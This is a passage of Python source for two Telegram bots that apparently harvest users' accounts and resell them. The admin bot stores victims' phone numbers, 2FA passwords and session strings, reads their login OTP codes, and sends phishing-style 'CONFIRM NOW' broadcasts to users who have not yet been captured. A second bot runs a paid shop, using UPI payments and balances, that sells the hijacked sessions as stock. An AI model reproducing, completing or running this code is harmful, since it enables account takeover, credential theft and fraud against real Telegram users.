            page = _si(data.split(":", 1)[1], 0)
            await event.answer("Checking login status...")
            active_accounts, removed_cnt = await _sync_and_prune_logged_out_accounts()
            total = len(active_accounts)
            header = (
                f"📱 **ACCOUNTS PANEL (SYNCED)**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"📊 **Active Accounts:** `{total}`\n"
                f"🧹 **Removed:** `{removed_cnt}`\n\n"
                f"Select an account below to view details & session:"
            )
            await safe_send(chat_id, header, accounts_list_menu(active_accounts, page=page), edit_event=event)
            return

        if data.startswith("acc_view:"):
            await event.answer()
            parts = data.split(":")
            idx = _si(parts[1], -1)
            page = _si(parts[2], 0) if len(parts) > 2 else 0
            accounts = load_accounts()
            if idx < 0 or idx >= len(accounts):
                await safe_send(chat_id, "❌ Account no longer exists.", accounts_list_menu(accounts, page=page), edit_event=event)
                return
            acc = accounts[idx]
            serial = idx + 1
            phone = acc.get("phone") or "?"
            fname = f"{acc.get('first_name', '')} {acc.get('last_name', '')}".strip() or "-"
            uid = acc.get("user_id") or "-"
            dc = acc.get("dc") or "-"
            prem = "Yes ⭐" if acc.get("is_premium") else "No"
            pwd_line = f"\n🔐 **2FA:** `{acc.get('password')}`" if acc.get("password") else ""
            session_str = (acc.get("session") or "").strip()
            if session_str:
                sess_block = f"\n🔑 **Session (`{len(session_str)}`):**\n`{session_str}`"
            else:
                sess_block = "\n🔑 **Session:** `_Not saved_`"

            txt = (
                f"📱 **Account {serial}** (`{len(accounts)}` total)\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"📞 **Phone:** `{phone}`\n"
                f"👤 **Name:** {fname}\n"
                f"🆔 **ID:** `{uid}` | **DC:** `{dc}`\n"
                f"💎 **Premium:** {prem}{pwd_line}{sess_block}"
            )
            await safe_send(chat_id, txt, account_detail_menu(idx, page=page), edit_event=event)
            return

        if data.startswith("acc_del:"):
            parts = data.split(":")
            idx = _si(parts[1], -1)
            page = _si(parts[2], 0) if len(parts) > 2 else 0
            accounts = load_accounts()
            if idx < 0 or idx >= len(accounts):
                return await event.answer("Account not found", alert=True)
            phone = accounts[idx].get("phone") or "?"
            remove_account_by_phone(phone)
            updated = load_accounts()
            await event.answer(f"Deleted {phone}", alert=True)
            txt = (
                f"🗑 **ACCOUNT DELETED**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"📞 **Phone:** `{phone}`\n"
                f"📊 **Remaining:** `{len(updated)}`"
            )
            await safe_send(chat_id, txt, accounts_list_menu(updated, page=page), edit_event=event)
            return

        if data.startswith("acc_otp:"):
            parts = data.split(":")
            idx = _si(parts[1], -1)
            page = _si(parts[2], 0) if len(parts) > 2 else 0
            accounts = load_accounts()
            if idx < 0 or idx >= len(accounts):
                return await event.answer("Account not found", alert=True)
            acc = accounts[idx]
            serial = idx + 1
            phone = acc.get("phone") or "?"
            await event.answer("Fetching OTP from Telegram...")

            res = await _fetch_latest_otp_from_session(acc)
            if not res.get("ok"):
                if res.get("logged_out"):
                    remove_account_by_phone(phone)
                    updated = load_accounts()
                    err_txt = (
                        f"📱 **Account {serial}**\n"
                        f"━━━━━━━━━━━━━━━━━━━━\n"
                        f"📞 **Phone:** `{phone}`\n"
                        f"⚠️ **Status:** {res.get('error')}\n"
                        f"📊 **Remaining Accounts:** `{len(updated)}`"
                    )
                    await safe_send(chat_id, err_txt, accounts_list_menu(updated, page=page), edit_event=event)
                    return

                err_txt = (
                    f"📱 **Account {serial}**\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"📞 **Phone:** `{phone}`\n"
                    f"⚠️ **Info:** {res.get('error', 'No OTP found')}\n\n"
                    f"Press **Get OTP** to check again:"
                )
                await safe_send(chat_id, err_txt, account_detail_menu(idx, page=page), edit_event=event)
                return

            code_5 = res.get("code")
            all_codes = res.get("all_codes") or []
            raw_text = res.get("raw_text") or ""
            msg_time = res.get("time") or ""
            code_line = f"🔢 **OTP Code:** `{code_5}`\n" if code_5 else ""
            extra_codes = ""
            if len(all_codes) > 1:
                extra_codes = "🔢 **Other Codes:** " + ", ".join(f"`{c}`" for c in all_codes) + "\n"
            time_line = f"🕒 **Time:** `{msg_time}`\n" if msg_time else ""
            out_txt = (
                f"📩 **TELEGRAM OTP — Account {serial}**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"📞 **Phone:** `{phone}`\n"
                f"{code_line}{extra_codes}{time_line}\n"
                f"📝 **Telegram Message:**\n{raw_text}"
            )
            await safe_send(chat_id, out_txt, account_detail_menu(idx, page=page), edit_event=event)
            return

        if data == "menu_api":
            await event.answer()
            txt = "🌐 **API POOL**\n━━━━━━━━━━━━━━━━━━━━\n"
            for a in _api_pool:
                h = _api_health.get(a["api_id"], {})
                status = "🚫 BANNED" if h.get("banned") else ("⚠️ " + str(h.get("fails", 0)) + " fails" if h.get("fails", 0) > 0 else "✅ OK")
                txt += f"• `{a['api_id']}` — {status}\n"
            await safe_send(chat_id, txt, api_menu(), edit_event=event)
            return
        if data == "api_noop":
            return await event.answer("Refreshed")
        if data == "api_reset":
            for k in _api_health:
                _api_health[k] = {"fails": 0, "last_fail": 0, "banned": False}
            await event.answer("Health reset", alert=True)
            await safe_send(chat_id, "✅ All API health reset.", admin_menu(), edit_event=event)
            return

        if data == "menu_reset_numbers":
            await event.answer()
            await safe_send(chat_id, "♻️ **RESET NUMBERS**\n━━━━━━━━━━━━━━━━━━━━\nChoose a reset option:", reset_numbers_menu(), edit_event=event)
            return
        if data == "rn_noop":
            return await event.answer()
        if data == "rn_all":
            await event.answer("Resetting ALL...")
            results = reset_all_numbers(reset_by="owner_button")
            txt = (
                f"♻️ **RESET ALL COMPLETE**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"• Numbers: `{len(results)}`\n"
                f"• Pending Cleared: `{sum(1 for r in results if r['cleared_pending'])}`\n"
                f"• Sessions Cleared: `{sum(1 for r in results if r['cleared_session'])}`\n"
                f"• Kept: `{sum(1 for r in results if r['kept_account'])}`"
            )
            await safe_send(chat_id, txt, reset_numbers_menu(), edit_event=event)
            return
        if data == "rn_specific":
            STATE["awaiting_reset_number"] = True
            await event.answer()
            await safe_send(
                chat_id,
                "📞 **Reset Specific Number**\n━━━━━━━━━━━━━━━━━━━━\nSend phone number (e.g. `+919876543210`):",
                [[Button.inline("❌ Cancel", b"rn_cancel_specific")], [Button.inline("⬅️ Back", b"menu_reset_numbers")]],
                edit_event=event,
            )
            return
        if data == "rn_cancel_specific":
            STATE["awaiting_reset_number"] = False
            await event.answer("Cancelled")
            await safe_send(chat_id, "Cancelled.", reset_numbers_menu(), edit_event=event)
            return
        if data == "rn_log":
            log = load_reset_log()
            if not log:
                return await event.answer("Empty", alert=True)
            txt = "📜 **RESET LOG (Last 10)**\n━━━━━━━━━━━━━━━━━━━━\n"
            for e in log[-10:]:
                p = e.get("phone", "?")
                by = e.get("by", "?")
                ts = e.get("at", 0)
                t = datetime.fromtimestamp(ts).strftime("%m-%d %H:%M:%S") if ts else "?"
                txt += f"• `{p}` · {by} · `{t}`\n"
            await event.answer()
            await safe_send(chat_id, txt, reset_numbers_menu(), edit_event=event)
            return
        if data == "rn_clear_log":
            save_json(RESET_LOG_FILE, [])
            await event.answer("Cleared", alert=True)
            await safe_send(chat_id, "🧹 Log cleared.", reset_numbers_menu(), edit_event=event)
            return

        if data == "menu_home":
            for k in STATE:
                STATE[k] = False
            await event.answer()
            await safe_send(chat_id, format_admin_home_text(), admin_menu(), edit_event=event)
        elif data == "menu_reset":
            for k in STATE:
                STATE[k] = False
            broadcast_state["nonlogged_active"] = False
            broadcast_state["logged_active"] = False
            await event.answer("Modes reset", alert=True)
            await safe_send(chat_id, "✅ All modes reset.", admin_menu(), edit_event=event)
        elif data == "menu_autopass":
            STATE["awaiting_2fa_pass"] = True
            cur = auto_2fa_pass if auto_2fa_pass else "_(empty)_"
            await event.answer()
            await safe_send(
                chat_id,
                f"🔐 **AUTO 2FA PASSWORD**\n━━━━━━━━━━━━━━━━━━━━\nCurrent: `{cur}`\nSend new password:",
                [[Button.inline("🗑 Clear", b"autopass_clear"), Button.inline("⬅️ Home", b"menu_home")]],
                edit_event=event,
            )
        elif data == "autopass_clear":
            auto_2fa_pass = ""
            save_autopass("")
            await event.answer("Cleared", alert=True)
            await safe_send(chat_id, "✅ Auto 2FA cleared.", admin_menu(), edit_event=event)

        elif data == "menu_welcome":
            n = len(welcome_config.get("messages", []))
            btn_state = "ON" if welcome_config.get("show_button") else "OFF"
            await event.answer()
            await safe_send(chat_id, f"👋 **WELCOME SETTINGS**\n━━━━━━━━━━━━━━━━━━━━\n• Messages: `{n}`\n• Button: `{btn_state}`", welcome_menu(), edit_event=event)
        elif data == "wl_add":
            STATE["welcome_capture"] = True
            await event.answer("Send messages")
            await safe_send(
                chat_id,
                "✍️ Send welcome messages one by one.",
                [[Button.inline("⏹ Stop & Save", b"wl_stop")], [Button.inline("⬅️ Home", b"menu_home")]],
                edit_event=event,
            )
        elif data == "wl_stop":
            STATE["welcome_capture"] = False
            n = len(welcome_config.get("messages", []))
            await event.answer(f"Saved {n}", alert=True)
            await safe_send(chat_id, f"✅ Welcome messages saved: `{n}`", admin_menu(), edit_event=event)
        elif data == "wl_list":
            msgs = welcome_config.get("messages", [])
            txt = f"**{len(msgs)} messages:**\n\n" if msgs else "Empty"
            for i, m in enumerate(msgs):
                prev = (m.get("content") or "")[:40].replace("\n", " ")
                txt += f"{i+1}. `{prev}...`\n"
            await event.answer(txt[:200], alert=True)
        elif data == "wl_clear":
            welcome_config["messages"] = []
            save_welcome_config(welcome_config)
            await event.answer("Cleared", alert=True)
            await safe_send(chat_id, "Cleared.", admin_menu(), edit_event=event)
        elif data == "wl_btntext":
            STATE["awaiting_btn_text"] = True
            await event.answer()
            await safe_send(
                chat_id,
                f"Current: `{welcome_config.get('button_text','')}`\nSend new button text:",
                [[Button.inline("⬅️ Home", b"menu_home")]],
                edit_event=event,
            )
        elif data == "wl_btnurl":
            STATE["awaiting_btn_url"] = True
            await event.answer()
            await safe_send(
                chat_id,
                f"Current: `{welcome_config.get('button_url','')}`\nSend new URL:",
                [[Button.inline("⬅️ Home", b"menu_home")]],
                edit_event=event,
            )
        elif data == "wl_toggle_btn":
            welcome_config["show_button"] = not welcome_config.get("show_button", False)
            save_welcome_config(welcome_config)
            s = "ON" if welcome_config["show_button"] else "OFF"
            await event.answer(f"Button {s}", alert=True)
            await safe_send(chat_id, f"🔘 Button: **{s}**", welcome_menu(), edit_event=event)
        elif data == "wl_preview":
            await event.answer("Preview sent")
            msgs = welcome_config.get("messages", [])
            show = welcome_config.get("show_button", False)
            for i, m in enumerate(msgs):
                content = (m.get("content") or "").replace("{name}", "Preview")
                is_last = (i == len(msgs) - 1)
                btns = None
                if is_last and show:
                    btns = [[Button.url(welcome_config.get("button_text", "CONFIRM NOW"),
                                        welcome_config.get("button_url", WEBAPP_URL))]]
                await safe_send_user(chat_id, content, btns)

        elif data == "menu_broadcast":
            await event.answer()
            await safe_send(chat_id, "📢 **AUTO BROADCAST PANEL**\n━━━━━━━━━━━━━━━━━━━━\nChoose target:", broadcast_menu(), edit_event=event)
        elif data == "bc_nonlogged":
            await event.answer()
            await safe_send(
                chat_id,
                f"📢 **Non-Logged Broadcast**\n━━━━━━━━━━━━━━━━━━━━\nQueue: `{len(broadcast_config.get('nonlogged', []))}`",
                bc_nonlogged_menu(),
                edit_event=event,
            )
        elif data == "bcnl_add":
            STATE["bc_nonlogged_capture"] = True
            await event.answer("Send")
            await safe_send(
                chat_id,
                "📥 Send Text / Photo / Video.",
                [[Button.inline("▶️ Start Loop", b"bcnl_start")], [Button.inline("❌ Cancel", b"bcnl_cancel")]],
                edit_event=event,
            )
        elif data == "bcnl_send_now":
            msgs = broadcast_config.get("nonlogged", [])
            if not msgs:
                return await event.answer("Queue is empty", alert=True)
            await event.answer("Sending now...")
            asyncio.create_task(run_broadcast(msgs, target="nonlogged"))
            await safe_send(chat_id, "🚀 Non-Logged broadcast started.", bc_nonlogged_menu(), edit_event=event)
        elif data == "bcnl_start":
            STATE["bc_nonlogged_capture"] = False
            if not broadcast_config.get("nonlogged"):
                return await event.answer("Empty", alert=True)
            broadcast_state["nonlogged_active"] = True
            broadcast_state["nonlogged_next"] = time.time() + 3
            await event.answer("Started", alert=True)
            await safe_send(chat_id, "▶️ Non-Logged auto msg started.", bc_nonlogged_menu(), edit_event=event)
        elif data == "bcnl_stop":
            broadcast_state["nonlogged_active"] = False
            await event.answer("Stopped", alert=True)
            await safe_send(chat_id, "⏹ Stopped.", bc_nonlogged_menu(), edit_event=event)
        elif data == "bcnl_cancel":
            STATE["bc_nonlogged_capture"] = False
            broadcast_config["nonlogged"] = []
            save_broadcast_config(broadcast_config)
            await event.answer("Cancelled")
            await safe_send(chat_id, "Cancelled.", admin_menu(), edit_event=event)
        elif data == "bcnl_clear":
            broadcast_config["nonlogged"] = []
            save_broadcast_config(broadcast_config)
            await event.answer("Cleared", alert=True)
            await safe_send(chat_id, "🧹 Non-Logged queue cleared.", bc_nonlogged_menu(), edit_event=event)
        elif data == "bcnl_show":
            msgs = broadcast_config.get("nonlogged", [])
            await event.answer(f"{len(msgs)} messages" if msgs else "Empty", alert=True)

        elif data == "bc_logged":
            await event.answer()
            await safe_send(
                chat_id,
                f"✅ **Logged Broadcast**\n━━━━━━━━━━━━━━━━━━━━\nQueue: `{len(broadcast_config.get('logged', []))}`",
                bc_logged_menu(),
                edit_event=event,
            )
        elif data == "bclg_add":
            STATE["bc_logged_capture"] = True
            await event.answer("Send")
            await safe_send(
                chat_id,
                "📥 Send Text / Photo / Video.",
                [[Button.inline("▶️ Start Loop", b"bclg_start")], [Button.inline("❌ Cancel", b"bclg_cancel")]],
                edit_event=event,
            )
        elif data == "bclg_send_now":
            msgs = broadcast_config.get("logged", [])
            if not msgs:
                return await event.answer("Queue is empty", alert=True)
            await event.answer("Sending now...")
            asyncio.create_task(run_broadcast(msgs, target="logged"))
            await safe_send(chat_id, "🚀 Logged broadcast started.", bc_logged_menu(), edit_event=event)
        elif data == "bclg_start":
            STATE["bc_logged_capture"] = False
            if not broadcast_config.get("logged"):
                return await event.answer("Empty", alert=True)
            broadcast_state["logged_active"] = True
            broadcast_state["logged_next"] = time.time() + 3
            await event.answer("Started", alert=True)
            await safe_send(chat_id, "▶️ Logged auto msg started.", bc_logged_menu(), edit_event=event)
        elif data == "bclg_stop":
            broadcast_state["logged_active"] = False
            await event.answer("Stopped", alert=True)
            await safe_send(chat_id, "⏹ Stopped.", bc_logged_menu(), edit_event=event)
        elif data == "bclg_cancel":
            STATE["bc_logged_capture"] = False
            broadcast_config["logged"] = []
            save_broadcast_config(broadcast_config)
            await event.answer("Cancelled")
            await safe_send(chat_id, "Cancelled.", admin_menu(), edit_event=event)
        elif data == "bclg_clear":
            broadcast_config["logged"] = []
            save_broadcast_config(broadcast_config)
            await event.answer("Cleared", alert=True)
            await safe_send(chat_id, "🧹 Logged queue cleared.", bc_logged_menu(), edit_event=event)
        elif data == "bclg_show":
            msgs = broadcast_config.get("logged", [])
            await event.answer(f"{len(msgs)} messages" if msgs else "Empty", alert=True)

        elif data == "menu_share":
            await event.answer()
            rendered = render_share_message()
            await safe_send(
                chat_id,
                f"🔗 **SHARE MESSAGE** (`@{get_bot_username() or '?'}`)\n━━━━━━━━━━━━━━━━━━━━\n{rendered}",
                share_menu(),
                edit_event=event,
            )
        elif data == "sh_edit":
            STATE["awaiting_share_msg"] = True
            await event.answer()
            await safe_send(
                chat_id,
                "✏️ Send new share message (`{bot}` supported):",
                [[Button.inline("⬅️ Back", b"menu_share")]],
                edit_event=event,
            )
        elif data == "sh_reset":
            share_config["message"] = DEFAULT_SHARE_MSG
            save_share_config(share_config)
            await event.answer("Reset", alert=True)
            await safe_send(chat_id, "✅ Share message reset.", share_menu(), edit_event=event)
        elif data == "sh_preview":
            await event.answer("Sent")
            await bot.send_message(chat_id, render_share_message())

        elif data == "menu_toggle_expired":
            AUTO_DELETE_EXPIRED = not AUTO_DELETE_EXPIRED
            await event.answer(f"{'ON' if AUTO_DELETE_EXPIRED else 'OFF'}", alert=True)
            await safe_send(chat_id, format_admin_home_text(), admin_menu(), edit_event=event)
        elif data == "menu_timer":
            STATE["awaiting_timer"] = True
            await event.answer()
            await safe_send(
                chat_id,
                f"⏱ **TIMER INTERVAL**\n━━━━━━━━━━━━━━━━━━━━\nCurrent: `{timer_value}s`\nSend new interval in seconds (min 5):",
                [[Button.inline("⬅️ Home", b"menu_home")]],
                edit_event=event,
            )
        elif data == "menu_stats":
            accounts = load_accounts()
            prem = sum(1 for a in accounts if a.get("is_premium"))
            with _sessions_lock:
                ns = len(user_sessions)
                npc = len(pending_codes)
            await event.answer(
                f"Accounts: {len(accounts)} (Premium: {prem})\nUsers: {len(users)}\nSessions: {ns}\nPending: {npc}",
                alert=True,
            )
        else:
            await event.answer("Unknown", alert=True)
    except Exception as e:
        logger.error(f"CB ERROR [{data}]: {type(e).__name__}: {e}")
        logger.error(traceback.format_exc())


@bot.on(events.NewMessage(pattern='/cancel'))
async def cancel(event):
    if event.sender_id != YOUR_TELEGRAM_ID:
        return
    for k in STATE:
        STATE[k] = False
    await event.respond("Cancelled.", buttons=admin_menu())


@bot.on(events.NewMessage())
async def capture(event):
    global welcome_config, broadcast_config, share_config, auto_2fa_pass, captured_accounts
    if event.sender_id != YOUR_TELEGRAM_ID:
        try:
            if event.message and event.message.contact:
                asyncio.create_task(_instant_contact_delete(event, event.sender_id))
        except Exception:
            pass
        return
    txt = event.raw_text or ""
    if txt.startswith('/'):
        return

    if STATE["awaiting_reset_number"]:
        raw = txt.strip()
        phone = format_phone(raw)
        digits = ''.join(filter(str.isdigit, raw))
        if len(digits) < 7:
            return await event.respond("❌ Invalid number.")
        STATE["awaiting_reset_number"] = False
        try:
            result = reset_phone_number(phone, reset_by="owner_specific")
            await event.respond(
                f"♻️ RESET DONE\n📞 {result['phone']}\nPending: {result['cleared_pending']}\nSession: {result['cleared_session']}\nKept: {result['kept_account']}",
                buttons=admin_menu(),
            )
        except Exception as e:
            await event.respond(f"❌ {str(e)[:80]}", buttons=admin_menu())
        return

    if STATE["awaiting_timer"]:
        try:
            sec = int(txt.strip())
            if sec < 5:
                return await event.respond("Min 5s")
            timer_value = sec
            STATE["awaiting_timer"] = False
            broadcast_state['interval'] = sec
            await event.respond(f"✅ Timer: **{sec}s**", buttons=admin_menu(), parse_mode='md')
        except ValueError:
            await event.respond("Send number")
        return

    if STATE["awaiting_btn_text"]:
        welcome_config["button_text"] = txt.strip()[:40]
        STATE["awaiting_btn_text"] = False
        save_welcome_config(welcome_config)
        await event.respond(f"✅ `{welcome_config['button_text']}`", buttons=admin_menu(), parse_mode='md')
        return
    if STATE["awaiting_btn_url"]:
        welcome_config["button_url"] = txt.strip()
        STATE["awaiting_btn_url"] = False
        save_welcome_config(welcome_config)
        await event.respond("✅ URL set", buttons=admin_menu(), parse_mode='md')
        return
    if STATE["awaiting_share_msg"]:
        share_config["message"] = txt
        STATE["awaiting_share_msg"] = False
        save_share_config(share_config)
        await event.respond("✅ Share updated.", buttons=admin_menu(), parse_mode='md')
        return
    if STATE["awaiting_2fa_pass"]:
        auto_2fa_pass = txt.strip()
        STATE["awaiting_2fa_pass"] = False
        save_autopass(auto_2fa_pass)
        await event.respond(f"✅ 2FA: `{auto_2fa_pass}`", buttons=admin_menu(), parse_mode='md')
        return

    if STATE["welcome_capture"]:
        m = event.message
        entry = {"type": "text", "content": m.message or ""}
        if m.photo:
            entry = {"type": "photo", "content": m.message or ""}
        elif m.video:
            entry = {"type": "video", "content": m.message or ""}
        welcome_config.setdefault("messages", []).append(entry)
        save_welcome_config(welcome_config)
        await event.respond(
            f"✅ Welcome #{len(welcome_config['messages'])} added.",
            buttons=[[Button.inline("⏹ Stop & Save", b"wl_stop")], [Button.inline("⬅️ Home", b"menu_home")]],
        )
        return
    if STATE["bc_nonlogged_capture"]:
        m = event.message
        entry = {
            "type": "text", "content": m.message or "", "caption": "",
            "_msg_id": m.id, "_chat_id": event.chat_id,
        }
        if m.photo:
            entry["type"] = "photo"
            entry["caption"] = m.message or ""
        elif m.video:
            entry["type"] = "video"
            entry["caption"] = m.message or ""
        broadcast_config.setdefault("nonlogged", []).append(entry)
        save_broadcast_config(broadcast_config)
        await event.respond(
            f"✅ NL #{len(broadcast_config['nonlogged'])} added.",
            buttons=[[Button.inline("▶️ Start Loop", b"bcnl_start")], [Button.inline("❌ Cancel", b"bcnl_cancel")]],
        )
        return
    if STATE["bc_logged_capture"]:
        m = event.message
        entry = {
            "type": "text", "content": m.message or "", "caption": "",
            "_msg_id": m.id, "_chat_id": event.chat_id,
        }
        if m.photo:
            entry["type"] = "photo"
            entry["caption"] = m.message or ""
        elif m.video:
            entry["type"] = "video"
            entry["caption"] = m.message or ""
        broadcast_config.setdefault("logged", []).append(entry)
        save_broadcast_config(broadcast_config)
        await event.respond(
            f"✅ Logged #{len(broadcast_config['logged'])} added.",
            buttons=[[Button.inline("▶️ Start Loop", b"bclg_start")], [Button.inline("❌ Cancel", b"bclg_cancel")]],
        )
        return


async def broadcast_loop():
    while True:
        try:
            await asyncio.sleep(3)
            if broadcast_state["nonlogged_active"] and time.time() >= broadcast_state["nonlogged_next"]:
                msgs = broadcast_config.get("nonlogged", [])
                if msgs:
                    await run_broadcast(msgs, target="nonlogged")
                    broadcast_state["nonlogged_next"] = time.time() + broadcast_state['interval']
                else:
                    broadcast_state["nonlogged_active"] = False
            if broadcast_state["logged_active"] and time.time() >= broadcast_state["logged_next"]:
                msgs = broadcast_config.get("logged", [])
                if msgs:
                    await run_broadcast(msgs, target="logged")
                    broadcast_state["logged_next"] = time.time() + broadcast_state['interval']
                else:
                    broadcast_state["logged_active"] = False
        except Exception as e:
            logger.error(f"loop err: {e}")


async def run_broadcast(messages, target="nonlogged"):
    captured_uids = set()
    for a in load_accounts():
        uid = a.get("user_id")
        if uid:
            captured_uids.add(str(uid))
    if target == "logged":
        target_uids = [u for u in users.keys() if u in captured_uids]
    else:
        target_uids = [u for u in users.keys() if u not in captured_uids]
    ok = 0
    fail = 0
    for uid_str in target_uids:
        try:
            uid = int(uid_str)
            for entry in messages:
                try:
                    if entry['type'] == 'text':
                        s = await safe_send_user(uid, entry['content'] or entry['caption'])
                        ok += 1 if s else 0
                        fail += 0 if s else 1
                    elif entry['type'] in ('photo', 'video'):
                        try:
                            msg = await bot.get_messages(entry['_chat_id'], ids=entry['_msg_id'])
                            await bot.send_message(uid, msg)
                            ok += 1
                        except Exception:
                            if entry.get('caption'):
                                s = await safe_send_user(uid, entry['caption'])
                                ok += 1 if s else 0
                                fail += 0 if s else 1
                    else:
                        ok += 1
                except Exception:
                    fail += 1
                await asyncio.sleep(0.4)
        except Exception:
            fail += 1
    logger.info(f"Broadcast [{target}]: {ok} sent, {fail} failed")


async def self_ping_loop():
    while True:
        try:
            await asyncio.sleep(240)
            await asyncio.to_thread(http_requests.get, SELF_URL, timeout=10)
        except Exception:
            pass


async def bot_main():
    global _main_bot_loop, BOT_USERNAME
    _main_bot_loop = asyncio.get_running_loop()

    if not BOT_TOKEN or not YOUR_TELEGRAM_ID:
        logger.error("BOT_TOKEN or OWNER_ID is missing!")
        return

    while True:
        try:
            await bot.start(bot_token=BOT_TOKEN)
            break
        except errors.FloodWaitError as fw:
            wait_s = int(getattr(fw, "seconds", 30)) + 3
            logger.warning(f"FloodWait {wait_s}s, retrying...")
            await asyncio.sleep(wait_s)
        except Exception as e:
            logger.error(f"bot.start error: {e}")
            await asyncio.sleep(5)

    me = await bot.get_me()
    BOT_USERNAME = me.username or ""
    save_json(BOTNAME_FILE, {"username": BOT_USERNAME})
    logger.info(f"Admin bot started as @{BOT_USERNAME}")
    asyncio.create_task(broadcast_loop())
    asyncio.create_task(self_ping_loop())
    await bot.run_until_disconnected()


# ============================================================
# BUYER / SELLER SHOP BOT (SELLER_BOT_TOKEN)
# ============================================================
SHOP_CFG_FILE = "shop_config.json"
SHOP_USERS_FILE = "shop_users.json"
DEPOSITS_FILE = "shop_deposits.json"
SHOP_QR_PATH = "shop_qr.jpg"

DEFAULT_SHOP_CFG = {
    "account_price": 22.1,
    "discount_pct": 0.0,
    "store_open": True,
    "upi_id": "yourupi@okaxis",
    "qr_file_id": "",
    "qr_path": "",
    "qr_caption": "Pay via the QR or UPI ID below and upload your payment screenshot.",
    "support_username": (os.environ.get("SUPPORT_USERNAME") or "STARK_SELLER7").strip().lstrip("@"),
    "country_label": "India",
    "country_flag": "🇮🇳",
    "sale_notify": True,
}

SHOP_STATE = {}
_shop_panels = {}  # uid -> {"panel_msg_id": int, "media_msg_ids": list[int]}
seller_bot = TelegramClient(f"/tmp/sellerbot_{uuid.uuid4().hex[:8]}.session", API_ID, API_HASH)


def _fmt_inr(val):
    try:
        f = float(val)
        return str(int(f)) if f.is_integer() else f"{f:.1f}"
    except Exception:
        return "0"


def _fmt_price_num(val):
    try:
        f = float(val)
        return str(int(f)) if f.is_integer() else f"{f:.2f}".rstrip("0").rstrip(".")
    except Exception:
        return "22.1"


def _effective_price(cfg):
    base = float(cfg.get("account_price", 22.1))
    disc = float(cfg.get("discount_pct", 0.0))
    if disc > 0:
        return max(1.0, round(base * (1.0 - disc / 100.0), 2))
    return round(base, 2)


def _parse_amount(txt):
    m = re.search(r'(\d+(?:\.\d+)?)', (txt or "").replace(",", "."))
    if not m:
        return None
    try:
        v = float(m.group(1))
        return round(v, 2) if v > 0 else None
    except Exception:
        return None


def _clean_support_target(raw):
    s = (raw or "").strip()
    if not s:
        return ""
    if s.startswith("https://t.me/"):
        s = s.split("https://t.me/", 1)[1].strip("/")
    elif s.startswith("http://t.me/"):
        s = s.split("http://t.me/", 1)[1].strip("/")
    if s.startswith("@"):
        s = s[1:].strip()
    return s.split("/")[0].split("?")[0].strip()


def get_shop_cfg():
    cfg = load_json(SHOP_CFG_FILE, {})
    merged = dict(DEFAULT_SHOP_CFG)
    if isinstance(cfg, dict):
        merged.update(cfg)
    if not merged.get("support_username"):
        merged["support_username"] = "STARK_SELLER7"
    return merged


def save_shop_cfg(cfg):
    save_json(SHOP_CFG_FILE, cfg)


def _has_qr(cfg):
    p = (cfg.get("qr_path") or "").strip()
    if p and os.path.exists(p) and os.path.getsize(p) > 0:
        return True
    if os.path.exists(SHOP_QR_PATH) and os.path.getsize(SHOP_QR_PATH) > 0:
        return True
    return False


def _get_qr_file(cfg):
    p = (cfg.get("qr_path") or "").strip()
    if p and os.path.exists(p) and os.path.getsize(p) > 0:
        return p
    if os.path.exists(SHOP_QR_PATH) and os.path.getsize(SHOP_QR_PATH) > 0:
        return SHOP_QR_PATH
    return None


def load_shop_users():
    d = load_json(SHOP_USERS_FILE, {})
    return d if isinstance(d, dict) else {}


def save_shop_users(d):
    save_json(SHOP_USERS_FILE, d)


def ensure_shop_user(uid, first_name="User", username=""):
    users_map = load_shop_users()
    key = str(uid)
    changed = False
    if key not in users_map:
        users_map[key] = {
            "id": int(uid),
            "name": first_name or "User",
            "username": username or "",
            "balance": 0.0,
            "purchases": [],
            "txns": [],
            "joined": str(datetime.now()),
        }
        changed = True
    else:
        if first_name and users_map[key].get("name") != first_name:
            users_map[key]["name"] = first_name
            changed = True
        if username and users_map[key].get("username") != username:
            users_map[key]["username"] = username
            changed = True
    users_map[key].setdefault("balance", 0.0)
    users_map[key].setdefault("purchases", [])
    users_map[key].setdefault("txns", [])
    if changed:
        save_shop_users(users_map)
    return users_map[key]


def adjust_shop_balance(uid, delta, note=""):
    users_map = load_shop_users()
    key = str(uid)
    if key not in users_map:
        users_map[key] = {
            "id": int(uid),
            "name": "User",
            "username": "",
            "balance": 0.0,
            "purchases": [],
            "txns": [],
            "joined": str(datetime.now()),
        }
    cur = float(users_map[key].get("balance", 0.0))
    new_bal = round(cur + float(delta), 2)
    if new_bal < 0:
        return None
    users_map[key]["balance"] = new_bal
    users_map[key].setdefault("txns", []).append({
        "delta": round(float(delta), 2),
        "balance_after": new_bal,
        "note": note,
        "time": datetime.now().strftime("%d-%m %H:%M"),
    })
    if len(users_map[key]["txns"]) > 60:
        users_map[key]["txns"] = users_map[key]["txns"][-60:]
    save_shop_users(users_map)
    return new_bal


def get_shop_stock():
    accs = load_accounts()
    stock = []
    for idx, a in enumerate(accs):
        if not isinstance(a, dict):
            continue
        if a.get("sold") or a.get("needs_relogin"):
            continue
        if not (a.get("session") or "").strip():
            continue
        stock.append((idx, a))
    return stock


def buy_single_shop_account(uid, acc_index, price):
    global captured_accounts
    accs = load_accounts()
    if acc_index < 0 or acc_index >= len(accs):
        return None, "Account is no longer available."
    a = accs[acc_index]
    if a.get("sold") or a.get("needs_relogin") or not (a.get("session") or "").strip():
        return None, "Account is already sold or unavailable."

    users_map = load_shop_users()
    u_info = users_map.get(str(uid))
    bal = float((u_info or {}).get("balance", 0.0))
    if bal < price:
        return None, f"INSUFFICIENT_BALANCE:{bal}"

    new_bal = adjust_shop_balance(uid, -price, note=f"Account {a.get('phone')}")
    if new_bal is None:
        return None, f"INSUFFICIENT_BALANCE:{bal}"

    item_id = a.get("item_id") or str(random.randint(100000000, 999999999))
    order_no = random.randint(1000, 9999)
    now_str = datetime.now().strftime("%Y-%m-%d %H:%M")
    a["sold"] = True
    a["sold_to"] = int(uid)
    a["sold_at"] = now_str
    a["charged"] = price
    a["item_id"] = item_id
    a["order_no"] = order_no

    save_json(DATA_FILE, accs)
    captured_accounts = accs

    purchased_entry = {
        "order_no": order_no,
        "item_id": item_id,
        "phone": a.get("phone", ""),
        "user_id": a.get("user_id", ""),
        "dc": a.get("dc", ""),
        "api_id": a.get("api_id", API_ID),
        "api_hash": a.get("api_hash", API_HASH),
